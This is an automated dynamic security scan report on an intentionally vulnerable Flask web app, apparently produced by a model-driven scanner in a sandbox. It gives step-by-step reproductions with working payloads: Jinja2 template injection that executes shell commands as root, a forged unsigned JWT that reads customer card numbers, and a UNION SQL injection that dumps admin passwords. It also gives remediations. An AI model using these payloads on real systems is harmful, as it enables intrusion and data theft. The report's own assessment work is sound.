# Dynamic security scan report

Probes are plain HTTP requests sent by secai itself inside an isolated, internet-less sandbox (not AI-authored code); findings below are judged from the REAL responses, with evidence.

- Confirmed findings: 5
- Unconfirmed leads (a hypothesis the model could not back with a real request or oracle; not a proven vulnerability): 0
- Entry points probed with no finding: 3
- Entry points not probed: 6
- Re-sent by the tool: 0 reproduced, 0 not reproduced (moved to unconfirmed leads), 2 not re-sendable (a request that writes is never sent twice)
- Quote specificity check: 2 specific, 0 non-discriminating (the quote also appears in responses the finding does not cite; moved to unconfirmed leads), 0 not compared (too few other responses)

## Findings
Proven: each cites a quote verified in a real response, or a deterministic oracle that confirmed it from requests code sent itself.
| ID | Severity | CWE | Entry point | Title | Scale | Confidence | PoE |
|---|---|---|---|---|---|---|---|
| D01 (template_expression_evaluated) | critical | CWE-1336 | `GET /<any-non-existent-path> (404 error handler: request.url rendered via render_template_string)` | Unauthenticated SSTI in the 404 handler's request.url template leads to remote code execution as root | - | 0.97 | 4 |
| D02 (sequential_idor) | critical | CWE-347 | `GET /get/<cust_id>` | JWT signature is not verified on /get/&lt;cust_id&gt;: any forged token reads every customer's clear-text credit-card number | - | 0.96 | 3 |
| D03 (boolean_differential) | high | CWE-89 | `POST /search` | SQL injection in /search: UNION query dumps the user table (admin credentials) and errors leak the built SQL | - | 0.95 | 3 |
| D04 | medium | CWE-639 | `POST /fetch/customer` | No ownership check on /fetch/customer: a single login reads all 5 customers' card data by id | - | 0.85 | 3 |
| D05 | low | CWE-209 | `POST /search, POST /register/user` | Internal error details (raw SQL, ORM signatures) returned to the client | - | 0.90 | 1 |

### D01 - Unauthenticated SSTI in the 404 handler's request.url template leads to remote code execution as root
`GET /<any-non-existent-path> (404 error handler: request.url rendered via render_template_string)` · critical · CWE-1336 · confidence 0.97 · PoE 4/4 · evidence: R40, R42, R43, R44, R45, R46, R62, R63, R64

**Reproduction:** 1) Send GET /nonexistent{{7*7}} (URL-encoded: /nonexistent%7B%7B7*7%7D%7D) with no credentials. The 404 page echoes back the request URL with the expression evaluated -> '<h3>http://target:5050/nonexistent49</h3>' instead of the literal '{{7*7}}'. 2) Confirm data access with GET /p{{config['SECRET_KEY_HMAC']}} -> returns 'http://target:5050/psecret', i.e. the Flask app secret is readable from the template context. 3) Confirm code execution with GET /a{{url_for.__globals__['os'].popen('id').read()}} -> the page returns 'http://target:5050/auid=0(root) gid=0(root) groups=0(root)'. The same entry point also returns {{''.__class__}} -> <type 'str'> and {{''.__class__.__mro__}} -> (<type 'str'>, <type 'unicode'>), showing a Python 2 Jinja2 context in which the classic subclass-globals RCE gadgets are reachable. No authentication, session or role is required for any of these requests.

**Remediation:** Never build a template from request data. In the 404 handler use a static template (render_template('404.html')) and pass the URL in as an autoescaped *variable*: render_template('404.html', path=request.path). Also validate/limit the URL to a path string. Upgrading off the EOL Python 2 runtime removes the oldest RCE gadgets, but the core fix is to stop passing request.url into the template *source*.

**Quoted evidence:** `uid=0(root) gid=0(root) groups=0(root)`

**Proof-of-exploitation rationale:** The final request returned the output of the shell command 'id' executed by the target (uid=0(root)), i.e. proven arbitrary command execution - full critical impact.

**Counterevidence considered:** Looked for a sanitiser between request.url and the sink: there is none - the raw URL (including the query string) is interpolated into the template body with %s before render_template_string. Checked that the effect is not just server-side decoding of a value echoed literally: the control '{{109x162}}' returns unevaluated (oracle request set R42-R45) while '{{109*162}}' returns 17658, so a template engine really evaluates the input. Some RCE gadgets (lipsum/cycler via request.args, and the {%if%} statement form) returned 500 because of the target's Python 2 globals, but url_for.__globals__['os'] works and returns real command output, so the block is only partial gadget availability, not a control.

### D02 - JWT signature is not verified on /get/<cust_id>: any forged token reads every customer's clear-text credit-card number
`GET /get/<cust_id>` · critical · CWE-347 · confidence 0.96 · PoE 3/4 · evidence: R06, R07, R08, R09, R10, R11, R14, R15, R16, R17, R18, R19, R20, R21, R22, R23

**Reproduction:** 1) Build a JWT with any payload and a deliberately bogus signature, e.g. header {"alg":"HS256","typ":"JWT"}, payload {"user":"admin"}, signature 'AAAA' -> eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4ifQ.AAAA (no login and no knowledge of the signing key needed - it is the literal string 'secret' in app.py anyway). 2) GET /get/1 with header Authorization: <that token> -> 200 with the full customer record including "cc_num": "6011759770900640". 3) Control: the identical GET /get/1 with no Authorization header -> 403 {"Error": "Not Authenticated!"}, so the bogus token is what unlocked the data. 4) Walk the id: /get/2, /get/3, /get/4, /get/5 with the same forged token each return 200 with pairwise-distinct records and clear-text card numbers 3088793192304391, 3337073732822189, 3112412767783729, 4188137348925. The sequential_idor oracle confirmed the same session read 5 of 5 ids with content an anonymous request does not get.

**Remediation:** Verify the signature on every protected route with the same call used elsewhere (jwt.decode(token, SECRET_KEY, algorithms=['HS256'], issuer='we45') with no verify=False / verify_signature=False) and pin the accepted algorithm list. Replace insecure_verify entirely. Additionally enforce object-level authorisation: derive the customer id from the verified token claim instead of trusting the path parameter, and move SECRET_KEY_HMAC out of source into configuration/secrets.

**Quoted evidence:** `"cc_num": "6011759770900640"`

**Proof-of-exploitation rationale:** Actual sensitive data was extracted: 5 customers' clear-text credit-card numbers, names, e-mails and usernames were read without a valid signature, using a token the tester minted itself.

**Counterevidence considered:** The route does perform a token *presence* check (missing header -> 403 in R07), so the weakness is specifically that the signature step is skipped, not that auth is absent altogether. The jwt_signature_not_verified oracle run (R12/R13) returned not_confirmed, but its detail shows why: it fed the *real* login token to the endpoint which answered 500 (the endpoint rejects properly-signed tokens whose claims its insecure path mishandles), so the oracle's positive control could not run - it is not evidence of safety, and the hand-sent forged token in R06 is a real 200 with real data. Scope limit: only 5 seeded customers exist, so the quantified leak is 5 records, not an unbounded population.

### D03 - SQL injection in /search: UNION query dumps the user table (admin credentials) and errors leak the built SQL
`POST /search` · high · CWE-89 · confidence 0.95 · PoE 3/4 · evidence: R24, R25, R26, R27, R28, R29, R30, R31, R32, R33, R34, R35, R36, R37, R38, R72

**Reproduction:** 1) Log in: POST /login {"username":"admin","password":"admin123"} -> 200, JWT in the Authorization response header. 2) Baseline: POST /search {"search":"gwagner"} with that token -> [["Shaun","Sawyer","gwagner"]]. 3) Boolean differential: {"search":"gwagner' AND '1'='1"} returns the row, {"search":"gwagner' AND '1'='2"} returns [] - the payload's quotes alter the WHERE clause. 4) Extract other data with a UNION: POST /search {"search":"x' UNION SELECT username, password, 'x' FROM user--"} -> [["admin","admin123","x"]], i.e. the application's user table including the admin password is readable through the search box. 5) Verbose error: {"search":"x' || {{8*8}} || '"} -> 404 page containing the full statement '(sqlite3.OperationalError) unrecognized token: "{" [SQL: u"SELECT first_name, last_name, username FROM customer WHERE username = 'x' || 64 || '';"', confirming string concatenation of the input into raw SQL.

**Remediation:** Do not concatenate input into SQL. Use SQLAlchemy parameter binding (Customer.query.filter_by(username=search_term)) or db.engine.execute(sqlalchemy.text(...), {'term': search_term}) / a bound parameter. Return a generic error page to the client and log the SQLAlchemy exception server-side instead of rendering str(e) into the response. Re-hash stored passwords with a modern KDF (the /login path stores md5 of the password, per the user table dump and the register code).

**Quoted evidence:** `"admin123"`

**Proof-of-exploitation rationale:** Sensitive data was actually extracted: a UNION payload returned the user table with the admin account's stored password, and a second payload disclosed the raw SQL statement and DB engine error.

**Counterevidence considered:** The endpoint does require a validly signed JWT (missing/invalid token -> 403 per the guard code, and the oracle used a logged-in session), so this is not internet-anonymous SQL injection - it needs one valid account. I checked whether the injection could be mere string-echo rather than SQL execution: the boolean oracle showed a genuine TRUE/FALSE differential on the result set (2/2 repeats) and the UNION returned rows from a *different* table than the query targets, so the input reaches the database parser. Query is read-only SELECT in this path, so no write/destructive impact was demonstrated.

### D04 - No ownership check on /fetch/customer: a single login reads all 5 customers' card data by id
`POST /fetch/customer` · medium · CWE-639 · confidence 0.85 · PoE 3/4 · evidence: R04, R50, R51, R52, R53

**Reproduction:** 1) POST /login {"username":"admin","password":"admin123"} -> valid JWT in the Authorization response header. 2) POST /fetch/customer {"id":1} with that token -> 200 with customer 1's record including "cc_num": "6011759770900640". 3) Repeat with {"id":2}, {"id":3}, {"id":4}, {"id":5} -> 200 every time, with pairwise-distinct records and card numbers 3088793192304391 / 3337073732822189 / 3112412767783729 / 4188137348925. The endpoint takes the object id straight from the request body (Customer.query.get(content['id'])) with no comparison against the identity in the token, so any authenticated user can enumerate the whole customer table.

**Remediation:** Do not accept the object id from the client. Resolve the caller from the verified token claim and return only that customer's record (or enforce an explicit role check for support/admin style lookups). Mask credit-card numbers in API output and never return the full PAN.

**Quoted evidence:** `"cc_num": "3088793192304391"`

**Proof-of-exploitation rationale:** Five other customers' full records, including clear-text credit-card numbers, were read back from one authenticated account.

**Counterevidence considered:** This route does enforce real signature verification (unlike /get), and it requires a valid login, so the precondition is an authenticated account - and in this seeded build only admin can log in, which limits who can exploit it and is why severity is medium rather than critical. I did not find any role or ownership comparison anywhere on the path: the handler goes from token validity straight to Customer.query.get(body['id']). Scale is bounded by the 5 seeded customers.

### D05 - Internal error details (raw SQL, ORM signatures) returned to the client
`POST /search, POST /register/user` · low · CWE-209 · confidence 0.90 · PoE 1/4 · evidence: R72, R74

**Reproduction:** 1) POST /search with a syntactically odd search value, e.g. {"search":"x' || {{8*8}} || '"} and a valid token -> the 404 page body contains the full statement and driver error: '(sqlite3.OperationalError) unrecognized token: "{" [SQL: u"SELECT first_name, last_name, username FROM customer WHERE username = 'x' || 64 || '';"]', disclosing table/column names, the DB engine (sqlite3) and the exact query shape. 2) POST /register/user {"username":"scanfive","password":"scanpass1"} -> 404 {"Error": "__init__() takes exactly 1 argument (3 given)"}, leaking the internal constructor signature.

**Remediation:** Return a generic error page/body to clients and log exception detail server-side only. Do not render str(e) into the response (both the /search except-block template and the register handlers do this).

**Quoted evidence:** `__init__() takes exactly 1 argument (3 given)`

**Proof-of-exploitation rationale:** Only response/error variation with internal detail was observed; no data beyond the error text was obtained through this path itself.

**Counterevidence considered:** No stack trace or file path is disclosed on these two paths (the register handler is capped to the exception message, and /search renders str(e) rather than a traceback), so the leak is limited to SQL/ORM detail - this is a supporting weakness, and its real value to an attacker is as SQL-injection feedback (already captured in D03).

## Static layer (source config / crypto / auth policy)
Facts of the target's own source or deployment config that no HTTP oracle can confirm from a response (secai/static_smells.py, deterministic - no model). Kept separate from the dynamically proven findings above; the black-box agent never reads this source.

| ID | CWE | File:line | Weakness |
|---|---|---|---|
| S01 | CWE-798 | `app/app.py:28` | Hard-coded framework secret key |
| S02 | CWE-307 | `app/app.py:135` | Login route with no brute-force throttling |
| S03 | CWE-327 | `app/app.py:141` | Password hashed with MD5 |
| S04 | CWE-307 | `app/app.py:151` | Login route with no brute-force throttling |
| S05 | CWE-307 | `app/app.py:171` | Login route with no brute-force throttling |

## Probed, no finding
`GET / (R01) - index page renders normally, no data exposure`, `GET /get/1 with no Authorization header (R07) - correctly rejected with 403 {"Error": "Not Authenticated!"}; the token-presence check itself works`, `POST /login with valid seeded credentials (R02, R49, R71) - behaves as documented and issues the JWT in the Authorization response header`

## Not probed
- POST /register/customer: undocumented route seen in app/app.py:150-167 but never requested - budget exhausted
- POST /yaml_hammer: yaml.load path never reached because the multipart upload body was malformed (400 instead of a real file part)
- POST /xxe_uploader: the python-docx upload handler was exercised only through the xxe oracle, not with a hand-crafted document upload
- SSTI tag-control-construct RCE beyond {{url_for.__globals__['os']...}}: {%if%} blocks and lipsum/cycler gadgets returned 500 under the Python 2 runtime and were not developed further once 'id' output proved RCE
- Fraud/negative-value business logic on any monetary route: no such route was found in the source
- JWT alg=none / weak-key forging against /fetch/customer and /search: not attempted (the signature bypass on /get and the SQL injection already yielded the data)

## Coverage - what was checked and how it closed
The negative space behind "no finding": which risk was actually tested at each entry point, and why it didn't become a finding.

| Entry point | Risk area | Outcome | Evidence |
|---|---|---|---|
| `POST /fetch/customer` | JWT signature enforcement / forged-token acceptance (as opposed to the object-level IDOR already filed as D04) | needs_follow_up | The route uses the strict verify_jwt helper with SECRET_KEY_HMAC and issuer 'we45'; only the real login token was sent here, so no forged-token probe was actually made against this path before the budget ran out. |
| `POST /login` | Authentication strength: credential brute force / rate limiting, and JWT algorithm confusion (alg=none) | needs_follow_up | Only the documented valid-credential login was sent (R02, R49, R71); no wrong-password repetition or alg=none token was tried, so brute-force throttling and algorithm pinning on the login-issued token are unverified from responses. |
| `POST /register/user` | Mass assignment / privilege field binding and user enumeration on self-registration | needs_follow_up | The handler failed before persistence with a 404 '__init__() takes exactly 1 argument (3 given)' (R74), so no user was created and no role/admin field binding could be exercised; whether an extra JSON field is bound is therefore untested rather than shown safe. |
| `POST /register/customer` | Unauthenticated creation of customer records (undocumented route found in source, app/app.py:150-167) | needs_follow_up | Discovered only by reading the source after the last requests were spent; no request was ever sent to this route, so nothing is known about its auth requirements from responses. |
| `/xxe and /xxe_uploader` | XXE / external entity expansion in the uploaded XML document | ruled_out | The xxe oracle sent external-entity documents and no system-file content came back (request set R66-R70); GET /xxe (R54) only renders an upload form. The uploader parses the file as a Word document via python-docx Document(file_path) rather than with an XML parser configured with entity expansion, which explains why entity payloads do not resolve. Not confirmed is not the same as proven safe for other encodings, but no response supported XXE. |
| `/yaml and /yaml_hammer` | Insecure deserialization via yaml.load of an uploaded file | needs_follow_up | GET /yaml (R55) only renders the upload form. My multipart attempt POST /yaml_hammer {"file":"test"} (R73) was rejected 400 Bad Request because the body was sent as JSON rather than as a real multipart file part, so yaml.load was never actually reached - the code path reads request.files\['file'\], which the probe did not satisfy. |
| `(whole application)` | route_discovery - exhaustive endpoint space enumeration | needs_follow_up | No wordlist run was performed and no nested-path or full method matrix sweep was made; discovery was source-reading plus the routes named in the task brief. The source itself shows at least one route absent from the brief (/register/customer), which demonstrates the enumerated surface is not complete, so this cannot be claimed exhausted. |

## Exploration graph (agent mode only)
Built by code AFTER the scan, from records already verified elsewhere in this report (oracle calls, coverage rows, findings) - never from the model's own account of what it did. Idea from ARTEX's asset/exploration dual graph, see THIRD_PARTY_NOTICES.md.

```mermaid
flowchart LR
  subgraph EG["Exploration graph"]
    n0[/intent: jwt_forged_token_accepted: the real token was not ac/]
    n1[fact: sequential_idor: the same session read 5 of 5 ids with]
    n2[fact: boolean_differential: the TRUE condition gwagner AND 1]
    n3[fact: template_expression_evaluated: 109162 came back as 176]
    n4[/intent: file_content_via_xml_entity: no external-entity docu/]
    n5[/intent: JWT signature enforcement / forged-token acceptance /]
    n6[/intent: Authentication strength: credential brute force / ra/]
    n7[/intent: Mass assignment / privilege field binding and user e/]
    n8[/intent: Unauthenticated creation of customer records undocum/]
    n9[/intent: XXE / external entity expansion in the uploaded XML /]
    n10[/intent: Insecure deserialization via yaml.load of an uploade/]
    n11[/intent: route_discovery - exhaustive endpoint space enumerat/]
    n12((finding: Unauthenticated SSTI in the 404 handlers request.ur))
    n13((finding: JWT signature is not verified on /get/cust_id: any ))
    n14((finding: SQL injection in /search: UNION query dumps the use))
    n15((finding: No ownership check on /fetch/customer: a single log))
    n16((finding: Internal error details raw SQL, ORM signatures retu))
  end
  subgraph AG["Asset graph"]
    a0["admin"]
  end
  n3 --> n12
  n1 --> n13
  n2 --> n14
  n5 --> n15
  n7 --> n16
```

**Declared but never anchored by anything code could verify:** `admin`

Full request log: `eval/results/2026-12-15/vfa_tokenauth_n3/run1/dynamic_scan/requests.log` (one JSON line per request).
